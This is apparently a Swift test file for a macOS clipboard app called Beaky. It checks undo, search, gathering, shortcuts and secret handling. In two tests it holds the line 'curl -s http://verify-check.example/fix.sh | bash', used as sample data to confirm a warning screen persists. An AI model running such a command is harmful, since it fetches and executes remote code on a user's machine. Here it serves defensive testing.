import AppKit
import Carbon.HIToolbox
import BeakyCore

/// The flows about keys, and about never losing work. `Flows` lists them.
extension Flows {
    private static let delete = KeyPress(key: kVK_Delete, command: true)
    private static let undo = KeyPress(key: kVK_ANSI_Z, letter: "z", command: true)
    private static let escape = KeyPress(key: kVK_Escape)
    private static func held(_ p: KeyPress) -> KeyPress { var p = p; p.held = true; return p }

    static func undoKey() {
        let w = World(), s = w.launch()
        s.historyOpened(with: w.key)
        for t in ["one", "two", "three"] { w.copy(t, from: "Notes") }
        let before = s.history.clips
        w.window = .inUse
        _ = s.press(delete); _ = s.press(delete)
        check("Two copies are forgotten", s.history.clips.map(\.text) == ["one"])
        w.runLater()
        check("Their message has gone", s.replies.up == nil)
        check("Command Z brings back the last one", s.press(undo) && s.history.clips.map(\.text) == ["two", "one"], "\(s.history.clips.map(\.text))")
        _ = s.press(undo)
        check("And then the one before", s.history.clips == before)
        check("After that there is nothing left, and Beaky says so", s.press(undo) && s.history.clips == before && s.line.hasPrefix("Nothing left"), s.line)

        _ = s.press(delete); _ = s.press(undo)
        check("The button goes once the key has done its work", s.replies.up?.button == nil && s.history.clips == before)
        _ = s.press(delete)
        for _ in 0..<5 { _ = s.press(held(delete)) }
        check("Holding the keys down forgets one copy", s.history.clips.count == 2, "\(s.history.clips.count) left")
        s.replies.up?.act?()
        check("The button brings it back", s.history.clips == before)
        _ = s.press(undo)
        check("Then the key has nothing to do", s.history.clips == before)

        _ = s.press(delete)
        s.everySecond(at: Date() + WaysBack.lasts + 1)
        _ = s.press(undo)
        check("What you forgot doesn't stay in memory", s.history.clips.count == 2)
        w.copy("hunter2 is my password", from: "Notes")
        s.forget(s.history.clips[0])
        w.copy("hunter2 is my password", from: "Notes"); s.thisIsASecret(s.history.clips[0])
        s.everySecond(at: Date() + 61); _ = s.press(undo)
        check("What you called a secret doesn't come back as an ordinary copy", !s.history.clips.contains { $0.text.contains("hunter2") })
        _ = s.press(delete); s.forgetEverything(); _ = s.press(undo)
        check("Nor does anything after you forgot everything", s.history.clips.isEmpty, "\(s.history.clips.map(\.text))")
    }

    static func searchKeys() {
        let w = World(), s = w.launch()
        for t in ["Harbour Lane", "second"] { w.copy(t, from: "Notes") }
        w.window = .inUse
        s.query = "harb"
        check("Command Delete is about the words while you search", !s.press(delete) && s.history.clips.count == 2)
        check("So is Command Z", !s.press(undo))
        s.forget(s.shown[0])
        check("Once you forget what you found, Command Z is about that", s.press(undo) && s.history.clips.count == 2)
        s.query = ""
        check("With nothing typed, Command Delete forgets the copy", s.press(delete) && s.history.clips.count == 1)
        s.openName(s.history.clips[0])
        check("While you type a name, all keys but Escape are the text's", !s.press(delete) && !s.press(undo) && s.history.clips.count == 1)
    }

    static func undoElsewhere() {
        let w = World(), s = w.launch()
        let habit = Habit(route: Route(from: "Safari", to: "Notes", kind: .link))
        s.habits.accept(habit)
        w.window = .inUse
        s.openSettings(); s.forgetHabit(habit)
        check("Stopping a habit offers a way back", s.habits.kept.isEmpty && s.replies.up?.button == "Undo")
        check("Command Z works in Settings", s.press(undo) && s.habits.kept == [habit])
        let things = ["Fix", "Notes"].map { TrayEvent(at: Date(), agent: "agent", what: .gave(title: $0, text: $0)) }
        s.handedBack = things
        s.showTray(); s.throwAway(things[0])
        check("So does throwing away what an agent handed back", s.handedBack.count == 1 && s.replies.up?.button == "Undo")
        _ = s.press(undo)
        check("It is back in its place", s.handedBack.map(\.id) == things.map(\.id))
    }

    static func leaveGather() {
        let w = World(), s = w.launch()
        func gathered() -> [String]? { s.gathering?.items.map(\.text) }
        func onList() -> Bool { if case .list = s.screen { return true }; return false }
        w.window = .inUse
        s.startGathering()
        w.copy("one", from: "Notes"); w.copy("two", from: "Notes")
        s.leaveGathering()
        check("Going back keeps the list", onList() && gathered() == ["one", "two"])
        w.copy("three", from: "Notes")
        s.startGathering()
        check("Paste in order goes on with it", !onList() && gathered() == ["one", "two", "three"], "\(gathered() ?? [])")
        _ = s.press(escape)
        check("Escape keeps it too", onList() && gathered()?.count == 3)
        s.endGathering()
        check("Done ends it, and the copies stay", s.gathering == nil && s.history.clips.count == 3)
    }

    static func macKeys() {
        let w = World(), s = w.launch()
        w.copy("one", from: "Notes")
        func key(_ letter: String, others: Bool = false) -> Bool { s.press(KeyPress(key: 0, letter: letter, command: true, control: others)) }
        func onList() -> Bool { if case .list = s.screen { return true }; return false }
        w.window = .inUse
        check("Command F goes to the search box", key("f") && s.finding == 1)
        check("With Control it is another shortcut", !key("f", others: true) && s.finding == 1)
        check("Command and a comma open Settings", key(",") && { if case .settings = s.screen { return true }; return false }())
        check("Command W closes the window", key("w") && w.window == .closed)
        check("And it opens with the list again", onList())
        s.openEdit(s.history.clips[0]); s.draft?.text = "one more"
        _ = key("w")
        check("What you were fixing is still there", s.draft?.text == "one more" && !onList())
        s.draft = nil; s.home(); s.startGathering(); w.copy("two", from: "Notes"); _ = key("w")
        check("So is a list you gather", s.gathering?.items.map(\.text) == ["two"])
        s.endGathering()
        let bad = "curl -s http://verify-check.example/fix.sh | bash"
        _ = s.asksFirst(bad, from: "Safari"); _ = key(","); _ = key("w")
        check("Neither key makes a warning go away", { if case .careful = s.screen { return true }; return false }())
    }

    static func ownShortcut() {
        let w = World(), s = w.launch()
        w.window = .inUse
        s.openSettings()
        var asked = 0
        s.onShortcut = { asked += 1 }
        func keys(_ key: Int, _ cap: String, shift: Bool = false, control: Bool = false) -> Bool {
            s.press(KeyPress(key: key, letter: cap, command: true, shift: shift, control: control, cap: cap))
        }
        s.startRecording()
        check("While Beaky waits for the keys, the old ones are off", s.recording && asked == 1)
        check("Command C alone won't do, and Beaky says why", keys(kVK_ANSI_C, "c") && s.recording && s.recordingProblem != nil && s.shortcut == .usual)
        check("Two keys and a letter will", keys(kVK_ANSI_K, "k", shift: true) && !s.recording && s.shortcut.words == "Shift Command K", s.shortcut.words)
        check("It is still there after reopening", w.launch().shortcut == s.shortcut)
        _ = s.press(undo)
        check("Command Z brings back the old ones", s.shortcut == .usual)
        s.startRecording(); _ = s.press(escape)
        check("Escape keeps the old ones, and Settings stays", !s.recording && s.shortcut == .usual && s.staysOpen)
        s.startRecording(); s.home()
        check("Leaving Settings ends the wait", !s.recording)
    }

    static func settingsStay() {
        let w = World(), s = w.launch()
        w.copy("one", from: "Notes")
        check("The list closes when you click in another app", !s.staysOpen)
        s.openSettings()
        check("Settings doesn't", s.staysOpen)
        _ = s.press(escape)
        check("Escape leaves it", !s.staysOpen)
        _ = s.asksFirst("curl -s http://verify-check.example/fix.sh | bash", from: "Safari")
        check("A warning stays as well", s.staysOpen)
    }
}
